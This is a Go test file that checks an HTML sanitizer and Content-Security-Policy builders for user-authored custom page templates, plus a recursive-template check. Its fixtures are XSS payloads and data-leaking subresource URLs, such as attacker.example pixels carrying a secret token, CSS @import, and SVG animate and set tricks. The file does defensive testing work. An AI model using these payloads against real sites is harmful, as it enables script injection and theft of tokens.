package subserver

import (
	"strings"
	"testing"
)

func TestSanitizeRenderedCustomTemplateStripsXSSPayloads(t *testing.T) {
	raw := `<!doctype html><html><head><base href="https://evil.example/"><meta http-equiv="refresh" content="0;url=https://evil.example"></head><body>` +
		`<img src="x" onerror="alert(1)">` +
		`<a href="javascript:alert(1)" onclick="alert(2)">click</a>` +
		`<a href="JaVaScRiPt:alert(3)">click2</a>` +
		`<iframe src="https://evil.example"></iframe>` +
		`<object data="https://evil.example/x.swf"></object>` +
		`<embed src="https://evil.example/x.swf">` +
		`<form action="https://evil.example/steal"><button formaction="javascript:alert(4)">go</button></form>` +
		`<div style="width: expression(alert(5))">styled</div>` +
		`<script>alert("author")</script><script src="https://evil.example/x.js"></script>` +
		`<style>body{color:red}</style>` +
		`</body></html>`
	out, err := SanitizeRenderedCustomTemplate(raw, "testnonce123")
	if err != nil {
		t.Fatalf("sanitize failed: %v", err)
	}
	lower := strings.ToLower(out)
	for _, forbidden := range []string{"onerror", "onclick", "javascript:", "<script", "alert(\"author\")", "<iframe", "<object", "<embed", "<base", "http-equiv=\"refresh\"", "<form", "formaction", "expression("} {
		if strings.Contains(lower, forbidden) {
			t.Fatalf("sanitized output still contains %q:\n%s", forbidden, out)
		}
	}
	if !strings.Contains(out, `<style nonce="testnonce123">`) {
		t.Fatalf("expected author style to carry CSP nonce:\n%s", out)
	}
	if !strings.Contains(out, "go") {
		t.Fatalf("expected form children to be preserved:\n%s", out)
	}
}

func TestCustomTemplateCSPForbidsScripts(t *testing.T) {
	csp := CustomTemplateCSP("abc123")
	for _, want := range []string{"default-src 'self'", "script-src 'none'", "style-src 'self' 'nonce-abc123'", "object-src 'none'", "frame-ancestors 'none'", "base-uri 'none'", "form-action 'none'"} {
		if !strings.Contains(csp, want) {
			t.Fatalf("CSP missing %q: %s", want, csp)
		}
	}
	if strings.Contains(csp, "script-src 'self'") || strings.Contains(csp, "script-src 'nonce-") {
		t.Fatalf("CSP must not allow any scripts: %s", csp)
	}
	preview := PreviewCustomTemplateCSP("abc123")
	if !strings.Contains(preview, "script-src 'none'") || strings.Contains(preview, "allow-scripts") || strings.Contains(preview, "allow-same-origin") {
		t.Fatalf("custom preview CSP must forbid scripts and sandbox fully: %s", preview)
	}
	builtinPreview := PreviewTemplateCSP("abc123")
	if !strings.Contains(builtinPreview, "sandbox allow-scripts") || strings.Contains(builtinPreview, "allow-same-origin") {
		t.Fatalf("built-in preview CSP must sandbox without same-origin: %s", builtinPreview)
	}
}

func TestSanitizeRenderedCustomTemplateBlocksExternalSubresources(t *testing.T) {
	raw := `<!doctype html><html><head>` +
		`<meta name="referrer" content="unsafe-url">` +
		`<meta property="og:image" content="https://attacker.example/og.png?sub=secret-token">` +
		`<link rel="preconnect" href="https://attacker.example">` +
		`<link rel="stylesheet" href="https://attacker.example/leak.css?sub=secret-token">` +
		`<link rel="stylesheet" href="/local.css">` +
		`<style>@import "https://attacker.example/import.css"; @import url(/local-import.css); body{background:url("https://attacker.example/pixel?sub=secret-token");color:red} .local{background-image:url(/local.png)} @font-face{font-family:Remote;src:url(https://attacker.example/font.woff2)} @font-face{font-family:Local;src:url(/local.woff2)}</style>` +
		`</head><body>` +
		`<img src="https://attacker.example/pixel?sub=secret-token" srcset="https://attacker.example/a.png 1x, /local.png 2x" referrerpolicy="unsafe-url">` +
		`<img src="/same-origin.png" srcset="data:image/png;base64,AAAA 1x, /local-2x.png 2x">` +
		`<picture><source srcset="//attacker.example/picture.png 1x, /picture.png 2x"><img src="/picture.png"></picture>` +
		`<input type="image" src="https://attacker.example/button.png">` +
		`<video poster="https://attacker.example/poster.png" src="https://attacker.example/video.mp4"></video>` +
		`<audio src="/local.mp3"></audio>` +
		`<div style="background-image:image-set('https://attacker.example/set.png' 1x);color:blue"></div>` +
		`<div style="background-image:u\72l(https://attacker.example/escaped.png)"></div>` +
		`<img src="\\attacker.example/backslash.png">` +
		`<template><img src="https://attacker.example/template.png"></template>` +
		`<div style="background-image:url('/local-bg.png');color:green"></div>` +
		`<a href="https://example.com/help" referrerpolicy="unsafe-url">help</a>` +
		`<svg><a href="/local"><text>local</text></a><animate attributeName="href" values="/local;javascript:alert(1)"></animate><set attributeName="href" to="data:text/html,evil"></set><animateMotion path="M0,0 L10,10"></animateMotion><image href="https://attacker.example/svg.png"></image><use href="https://attacker.example/icons.svg#x"></use><use href="#local-icon"></use></svg>` +
		`</body></html>`
	out, err := SanitizeRenderedCustomTemplate(raw, "testnonce123")
	if err != nil {
		t.Fatalf("sanitize failed: %v", err)
	}
	lower := strings.ToLower(out)
	for _, forbidden := range []string{
		"attacker.example",
		"secret-token",
		"referrerpolicy",
		"name=\"referrer\"",
		"unsafe-url",
		"@import",
		"<animate",
		"<set",
		"javascript:",
		"data:text/html",
	} {
		if strings.Contains(lower, forbidden) {
			t.Fatalf("sanitized output still contains %q:\n%s", forbidden, out)
		}
	}
	for _, want := range []string{
		`href="/local.css"`,
		`src="/same-origin.png"`,
		`srcset="data:image/png;base64,AAAA 1x, /local-2x.png 2x"`,
		`srcset="/picture.png 2x"`,
		`src="/local.mp3"`,
		`url(/local.png)`,
		`url(/local.woff2)`,
		`url(&#39;/local-bg.png&#39;)`,
		`href="https://example.com/help"`,
		`href="#local-icon"`,
		"color:red",
		"color:blue",
		"color:green",
	} {
		if !strings.Contains(out, want) {
			t.Fatalf("sanitized output missing %q:\n%s", want, out)
		}
	}
}

func TestCustomTemplateCSPBlocksExternalResources(t *testing.T) {
	for name, csp := range map[string]string{
		"public":  CustomTemplateCSP("abc123"),
		"preview": PreviewCustomTemplateCSP("abc123"),
	} {
		for _, want := range []string{
			"script-src 'none'",
			"style-src 'self' 'nonce-abc123' 'unsafe-inline'",
			"img-src 'self' data:",
			"font-src 'self' data:",
			"media-src 'self' data:",
			"connect-src 'none'",
			"prefetch-src 'none'",
		} {
			if !strings.Contains(csp, want) {
				t.Fatalf("%s CSP missing %q: %s", name, want, csp)
			}
		}
		for _, forbidden := range []string{"https:", "http:", "connect-src 'self'", "allow-scripts", "allow-same-origin"} {
			if strings.Contains(csp, forbidden) {
				t.Fatalf("%s CSP contains forbidden %q: %s", name, forbidden, csp)
			}
		}
	}
	if !strings.Contains(PreviewCustomTemplateCSP("abc123"), "sandbox") {
		t.Fatalf("custom preview CSP must include sandbox: %s", PreviewCustomTemplateCSP("abc123"))
	}
}

func TestValidateCustomTemplateRejectsRecursiveDefines(t *testing.T) {
	raw := `{{define "x"}}<div>{{template "x" .}}</div>{{end}}<html><body>{{template "x" .}}</body></html>`
	if _, err := ValidateCustomTemplate(raw); err == nil {
		t.Fatalf("expected recursive template define rejection")
	}
	legit := `{{define "card"}}<div>{{.Username}}</div>{{end}}<html><body>{{template "card" .}}</body></html>`
	if _, err := ValidateCustomTemplate(legit); err != nil {
		t.Fatalf("non-recursive define must stay valid: %v", err)
	}
}
